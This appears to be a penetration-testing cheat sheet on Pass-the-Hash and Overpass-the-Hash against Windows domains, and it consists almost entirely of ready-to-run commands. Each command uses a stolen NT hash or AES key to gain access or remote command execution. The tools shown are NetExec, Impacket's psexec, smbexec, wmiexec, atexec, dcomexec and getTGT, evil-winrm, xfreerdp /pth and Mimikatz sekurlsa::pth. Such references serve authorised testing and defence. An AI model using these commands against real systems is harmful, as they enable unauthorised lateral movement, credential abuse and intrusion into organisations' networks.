# Pass-the-Hash

Pass-the-Hash (PtH) authenticates with an NT hash instead of a cleartext password. Overpass-the-Hash converts an NT hash or AES key into a Kerberos TGT for Kerberos-only services.

## NetExec (`nxc`)

```bash
# SMB (domain & local account)
nxc smb <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>'
nxc smb <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>' --local-auth

# WinRM & MSSQL
nxc winrm <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>'
nxc mssql <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>'
```

## Impacket, WinRM & RDP

```bash
# SMB & WMI & DCOM
impacket-psexec '<DOMAIN>/<USERNAME>@<TARGET_IP>' -hashes ':<NT_HASH>'
impacket-smbexec '<DOMAIN>/<USERNAME>@<TARGET_IP>' -hashes ':<NT_HASH>'
impacket-atexec '<DOMAIN>/<USERNAME>@<TARGET_IP>' -hashes ':<NT_HASH>' 'whoami'
impacket-wmiexec '<DOMAIN>/<USERNAME>@<TARGET_IP>' -hashes ':<NT_HASH>'
impacket-dcomexec '<DOMAIN>/<USERNAME>@<TARGET_IP>' -hashes ':<NT_HASH>'

# WinRM (evil-winrm)
evil-winrm -i <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>'

# RDP (requires Restricted Admin Mode enabled on target)
xfreerdp /u:'<USERNAME>' /pth:<NT_HASH> /v:<TARGET_IP> /cert:ignore
```

```cmd
:: Windows Mimikatz PtH (spawns process with injected NTLM credentials)
mimikatz.exe "privilege::debug" "sekurlsa::pth /user:<USERNAME> /domain:<DOMAIN> /ntlm:<NT_HASH> /run:mstsc.exe" exit
```

## Overpass-the-Hash (Kerberos)

```bash
# Request TGT using NT hash or AES256 key, then authenticate with -k
impacket-getTGT -hashes ':<NT_HASH>' '<DOMAIN>/<USERNAME>' -dc-ip <DC_IP>
impacket-getTGT -aesKey '<AES256_KEY>' '<DOMAIN>/<USERNAME>' -dc-ip <DC_IP>
export KRB5CCNAME='<USERNAME>.ccache'
impacket-wmiexec -k -no-pass '<DOMAIN>/<USERNAME>@<TARGET_HOST>'
```

A successful hash login only proves the credential works. Enumerate the access level before executing commands.
